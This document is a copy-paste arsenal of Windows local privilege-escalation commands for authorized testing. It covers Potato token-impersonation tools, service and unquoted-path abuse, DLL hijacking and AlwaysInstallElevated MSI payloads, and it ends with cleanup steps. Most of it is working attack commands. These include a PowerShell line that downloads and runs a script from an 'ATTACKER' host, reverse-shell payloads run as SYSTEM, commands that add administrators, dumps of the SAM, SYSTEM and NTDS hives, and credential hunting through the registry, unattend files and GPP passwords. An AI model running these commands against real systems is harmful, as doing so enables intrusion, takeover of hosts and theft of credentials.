# Windows Privesc Command Arsenal — `godmode-windows-privesc`

Full copy-paste command set for authorized local privilege escalation on Windows. Pick by the privilege/primitive you found during enumeration; each block notes when/why it works and what it leaves behind. `SKILL.md` carries the curated subset and the decision tree — this file is the long tail. **Check `whoami /priv` before dropping Potato tooling, restore every service/registry/binary you change, and verify any kernel CVE against `systeminfo` hotfixes + the MSRC advisory before firing.**

Legend: `<svc>` = service name; `<NT>` = NTLM hash; replace paths/names as noted. `:: ` = cmd comment; `#` = PowerShell comment.

---

## 1. Orientation & enumeration (privilege-first)

```cmd
:: identity + the single most important check — privileges decide the fastest path
whoami /priv
whoami /groups                 :: integrity level (Mandatory Label\...) + group membership
whoami /all
:: SeImpersonatePrivilege / SeAssignPrimaryTokenPrivilege  → Potato family → SYSTEM   [fastest]
:: SeBackupPrivilege / SeRestorePrivilege                  → read SAM/SYSTEM/NTDS, write protected files
:: SeDebugPrivilege                                        → dump LSASS / token theft (usually already admin)
:: SeTakeOwnershipPrivilege                                → own + reACL any object
:: SeLoadDriverPrivilege                                   → load a vulnerable/malicious driver (BYOVD)
:: SeTcbPrivilege / SeCreateTokenPrivilege                 → act as part of the OS / forge tokens

:: host + patch context
systeminfo                                 :: OS build + installed hotfixes (patch gap for kernel CVEs)
hostname & ver
:: NOTE: wmic is deprecated and removed/off by default on Windows 11 24H2+ (KB5067470, now a Feature on Demand).
:: Use PowerShell CIM instead where wmic is absent:
::   Get-CimInstance Win32_OperatingSystem | Select Caption,Version,BuildNumber,OSArchitecture
::   Get-CimInstance Win32_QuickFixEngineering | Select HotFixID,InstalledOn   (feed to Watson/wesng)
wmic os get Caption,Version,BuildNumber,OSArchitecture   :: (legacy; only where wmic FoD still installed)
wmic qfe get HotFixID,InstalledOn                        :: patch list (legacy wmic)
echo %PROCESSOR_ARCHITECTURE%
```

### Automated enumeration

```cmd
:: winPEAS — run targeted/quiet modes where stealth matters
winPEASx64.exe quiet servicesinfo applicationsinfo         :: services + installed apps only
winPEASx64.exe quiet cmd fast                               :: fast pass
:: PowerUp (PowerShell) — one-shot audit (AMSI will likely flag it)
powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/PowerUp.ps1');Invoke-AllChecks"
powershell -ep bypass -c "Invoke-AllChecks | Out-File -Encoding ASCII checks.txt"
:: SharpUp (compiled, AMSI-friendlier)
SharpUp.exe audit
:: accesschk (Sysinternals) — authoritative ACL checks
accesschk.exe /accepteula -uwcqv "Authenticated Users" *       :: services writable by low-priv
accesschk.exe /accepteula -uwcqv "Users" *
accesschk.exe /accepteula -uwdqs "Authenticated Users" c:\     :: writable dirs
accesschk.exe /accepteula -uwqs "Users" c:\*.*                 :: writable files
:: patch-gap CVE matchers (offline — feed systeminfo)
:: Watson (compiled), wesng:  python wes.py systeminfo.txt --exploits-only
```

### Manual essentials

```cmd
systeminfo                                   :: OS build + hotfixes
Get-CimInstance Win32_Service | ? StartMode -eq Auto | Select Name,DisplayName,PathName,StartName  :: CIM (wmic gone on 24H2+)
sc qc <svc>                                  :: binary path + start account (LocalSystem?) — built-in, always present
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
cmdkey /list                                 :: stored runas /savecred credentials
reg query HKLM /f password /t REG_SZ /s      :: registry creds (winlogon autologon, VNC, PuTTY, SNMP)
dir /s *pass* *cred* *.config *.xml *.ini 2>nul | findstr /i "pass pwd cred"
```

---

## 2. Potato family — SeImpersonate / SeAssignPrimaryToken → SYSTEM

`SeImpersonatePrivilege` is default for `IIS APPPOOL\*`, `NT SERVICE\MSSQLSERVER`, `LOCAL SERVICE`, `NETWORK SERVICE`. Coerce a SYSTEM authentication, capture + impersonate its token. **This is the single most common and reliable Windows LPE path.** Selection matrix:

| Tool | Best on | Mechanism | When to pick |
|---|---|---|---|
| **GodPotato** | Win8–11, Server 2012–2022 | DCOM + RPC/OXID token capture | **First choice** — widest coverage; match the `.NET` build to the host |
| **PrintSpoofer** | Win10 / Server 2016–2019 | Print Spooler named-pipe impersonation | spooler running; clean + reliable |
| **JuicyPotatoNG** | newer builds where classic JuicyPotato is dead | CLSID + local OXID (port 10247) trick | spooler off / classic COM patched |
| **DCOMPotato** | spooler disabled | specific DCOM service objects | PrintSpoofer/RoguePotato blocked |
| **RoguePotato** | Server 2019 | external OXID resolver redirect (needs 135 relay) | legacy fallback |
| **SweetPotato / PrintSpooferNet** | mixed | collection wrapping several coercion methods | convenience |

```cmd
:: GodPotato — match -NET2/-NET4 to installed runtime
GodPotato-NET4.exe -cmd "cmd /c whoami"
GodPotato-NET4.exe -cmd "C:\windows\temp\rev.exe"          :: run a reverse shell as SYSTEM
:: PrintSpoofer
PrintSpoofer.exe -i -c cmd                                  :: interactive SYSTEM cmd
PrintSpoofer.exe -c "C:\windows\temp\rev.exe"
:: JuicyPotatoNG
JuicyPotatoNG.exe -t * -p "C:\windows\system32\cmd.exe" -a "/c whoami"
:: RoguePotato (needs attacker relay on 135 → 9999)
RoguePotato.exe -r ATTACKER -e "C:\windows\system32\cmd.exe" -l 9999   :: -e is required; -c {CLSID} optional
:: DCOMPotato — ships two variants (PrintNotify / McpManagementService objects)
PrintNotifyPotato.exe whoami
```

Pitfalls: no `SeImpersonate` → none of these work (don't drop them). Wrong GodPotato `.NET` build = silent failure. Post-PrintNightmare hardening disables the spooler → PrintSpoofer/RoguePotato fail, pivot to GodPotato/DCOMPotato/JuicyPotatoNG.

---

## 3. Service misconfigurations

```cmd
:: (a) Weak service ACL — you can reconfigure binPath (SERVICE_CHANGE_CONFIG):
accesschk.exe /accepteula -uwcqv "Authenticated Users" *
:: confirm with sc sdshow <svc>  (look for RP WP DC = start/stop/change-config for your SID/group)
sc config <svc> binpath= "cmd /c net localgroup administrators %USERNAME% /add"
sc stop <svc> & sc start <svc>
sc config <svc> binpath= "<ORIGINAL BINPATH>"          :: RESTORE — record the original first
net localgroup administrators %USERNAME% /delete       :: cleanup the added membership
:: non-destructive PoC alternative: binpath= a benign exe that writes a timestamped proof file as SYSTEM

:: (b) Modifiable service binary — overwrite the EXE the service runs, then restart:
accesschk.exe /accepteula -quvw "C:\path\service.exe"  :: FILE_WRITE_DATA for your group?
copy /y payload.exe "C:\path\service.exe"              :: back up the original first!
sc stop <svc> & sc start <svc>

:: (c) Weak registry ACL on the service key — point ImagePath at your binary:
reg query HKLM\SYSTEM\CurrentControlSet\Services\<svc>
accesschk.exe /accepteula -kvuqsw "Authenticated Users" HKLM\System\CurrentControlSet\Services
reg add HKLM\SYSTEM\CurrentControlSet\Services\<svc> /v ImagePath /t REG_EXPAND_SZ /d "C:\tmp\p.exe" /f
sc start <svc>

:: (d) PowerUp helpers (automate the above):
powershell -ep bypass -c "Invoke-ServiceAbuse -Name '<svc>' -UserName 'DOMAIN\user'"
```

---

## 4. Unquoted service path

A path like `C:\Program Files\My App\svc.exe` with no quotes makes Windows try `C:\Program.exe`, then `C:\Program Files\My.exe`, etc.

```cmd
:: find unquoted auto-start services with a space and no quotes, outside system dirs:
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """
:: check write access to each gap directory:
accesschk.exe /accepteula -uwdqs "Authenticated Users" "C:\Program Files"
:: writable gap? drop a payload named for the first space-truncated token:
copy payload.exe "C:\Program.exe"                      :: or "C:\Program Files\My.exe"
sc stop <svc> & sc start <svc>
del "C:\Program.exe"                                   :: cleanup
:: PowerUp:  Get-UnquotedService ; Write-ServiceBinary ; Restore-ServiceBinary
```

---

## 5. DLL search-order / phantom-DLL hijacking

```cmd
:: 1. find a target that loads a DLL from a writable location or a MISSING DLL:
::    ProcMon filter -> Result = "NAME NOT FOUND", Path ends ".dll"  (phantom DLL)
::    also check the app's own dir, cwd, and PATH dirs for write access.
:: 2. check writable PATH dirs (either DLL or binary hijack):
powershell -c "$env:Path -split ';' | % { if (Test-Path $_) { icacls $_ } }" | findstr /i "Everyone Users (M) (F) (W)"
:: 3. drop a proxy DLL exporting the expected functions (forward to the real DLL) with a DllMain
::    payload, named after the missing/hijackable DLL, into the first writable search-order dir:
copy evil.dll "C:\path\in\search\order\missing.dll"
:: 4. (re)start the target process/service, then remove the DLL afterward.
:: Build a proxy DLL quickly:  https://github.com/Flangvik/SharpDllProxy  or DLLSideloader.
:: PowerUp:  Find-ProcessDLLHijack ; Find-PathDLLHijack ; Write-HijackDll
```

---

## 6. AlwaysInstallElevated (MSI → SYSTEM)

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
:: BOTH must be 0x1. Then any MSI runs as SYSTEM:
:: build payload MSI on attacker:  msfvenom -p windows/x64/exec CMD="net localgroup administrators user /add" -f msi -o evil.msi
:: or:  msfvenom -p windows/x64/shell_reverse_tcp LHOST=.. LPORT=.. -f msi -o evil.msi
msiexec /quiet /qn /i C:\tmp\evil.msi
:: PowerUp:  Get-RegistryAlwaysInstallElevated ; Write-UserAddMSI
del C:\tmp\evil.msi                                    :: cleanup
```

---

## 7. Token manipulation (SeDebug / held handle)

```cmd
:: With SeDebugPrivilege or a duplicable privileged token handle, impersonate/steal a primary token.
:: Most Potato tools do this internally. Manual options:
:: - Incognito (meterpreter):  load incognito ; list_tokens -u ; impersonate_token "NT AUTHORITY\SYSTEM"
:: - Rubeus/SharpImpersonation / CreateProcessWithTokenW chains (SeImpersonate)
:: - PsGetSID / ProcessHacker to find a SYSTEM process, duplicate its token, CreateProcessAsUser.
:: - SeDebug → migrate into / dump a SYSTEM process (see godmode-credential-access for LSASS).
```

---

## 8. SeBackup / SeRestore / SeTakeOwnership (read protected files → offline creds)

```cmd
:: SeBackupPrivilege lets you read any file regardless of ACL (backup semantics):
:: dump the registry hives, parse offline with secretsdump (→ godmode-credential-access):
reg save HKLM\SAM C:\tmp\sam.save & reg save HKLM\SYSTEM C:\tmp\system.save & reg save HKLM\SECURITY C:\tmp\security.save
:: or use robocopy /b (backup mode) / esentutl to copy locked files:
robocopy /b C:\Windows\NTDS C:\tmp ntds.dit
esentutl.exe /y /vss C:\Windows\NTDS\ntds.dit /d C:\tmp\ntds.dit
:: diskshadow scripted VSS copy of a locked file (SeBackup):
echo set context persistent nowriters > C:\tmp\ds.txt & echo add volume c: alias z >> C:\tmp\ds.txt & echo create >> C:\tmp\ds.txt & echo expose %%z%% x: >> C:\tmp\ds.txt
diskshadow /s C:\tmp\ds.txt
:: SeTakeOwnership: take ownership then re-ACL a target (e.g. a SYSTEM-run binary) you then replace:
takeown /f "C:\Windows\System32\target.exe" & icacls "C:\Windows\System32\target.exe" /grant %USERNAME%:F
:: ALWAYS delete the hive dumps / VSS exposures afterward.
```

---

## 9. Stored credentials & secrets hunting

```cmd
cmdkey /list                                               :: runas /savecred targets
vaultcmd /listcreds:"Windows Credentials" /all
:: autologon / winlogon:
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
:: unattended install files (plaintext/base64 admin passwords):
dir /s /b C:\unattend.xml C:\Windows\Panther\Unattend.xml C:\Windows\Panther\Unattend\Unattend.xml C:\Windows\system32\sysprep\sysprep.inf C:\Windows\system32\sysprep\unattend.xml 2>nul
:: Group Policy Preferences cpassword (public AES key → decrypt):
findstr /S /I cpassword \\<domain>\sysvol\<domain>\policies\*.xml
:: gpp-decrypt <blob>   (Kali) or Get-GPPPassword (PowerSploit)
:: app-specific stored creds:
:: PuTTY sessions:  reg query HKCU\Software\SimonTatham\PuTTY\Sessions
:: WinSCP:  reg query HKCU\Software\Martin Prikryl\WinSCP 2\Sessions
:: VNC:  reg query "HKLM\SOFTWARE\RealVNC\WinVNC4" /v password  (fixed-key decryptable)
:: saved RDP:  cmdkey /list + DPAPI creds (→ godmode-credential-access)
:: WSL:  type %LOCALAPPDATA%\lxss\rootfs\etc\shadow ; WSL often runs as root → pivot
:: history / configs:
type %USERPROFILE%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
findstr /si password *.txt *.ini *.config *.xml *.json 2>nul
```

---

## 10. Scheduled tasks & autoruns (privesc on admin logon)

```cmd
:: tasks running as SYSTEM/admin that point at a writable binary or script:
schtasks /query /fo LIST /v | findstr /i "TaskName Run As User Task To Run"
:: check write access to each "Task To Run" target; replace it, wait for the trigger.
:: writable Run keys (HKLM = all users, needs admin to write; HKCU = your user):
accesschk.exe /accepteula -kvuqsw "Authenticated Users" HKLM\Software\Microsoft\Windows\CurrentVersion\Run
:: Autoruns (GUI/CLI) enumerates every autostart ASEP:
autorunsc.exe -accepteula -a * -c > autoruns.csv
```

---

## 11. Post-exploit: prove + stabilize + clean (safe PoC)

```cmd
whoami                                                     :: expect: nt authority\system  — primary evidence
whoami /priv                                               :: screenshot before/after
:: read a non-sensitive SYSTEM-only resource or a planted canary, NOT live secrets.
:: CLEAN UP (record each in the report):
sc config <svc> binpath= "<ORIGINAL>"                      :: restore service config
reg delete HKCU\Software\Classes\ms-settings /f            :: remove UAC-bypass key
del C:\tmp\p.exe C:\tmp\evil.msi C:\path\missing.dll "C:\Program.exe" 2>nul
net localgroup administrators <addeduser> /delete          :: remove added membership
net user <addeduser> /delete                               :: remove added account
del C:\tmp\sam.save C:\tmp\system.save C:\tmp\security.save C:\tmp\ntds.dit 2>nul
:: restore any replaced binary from your backup; re-run Autoruns to confirm no residue.
```
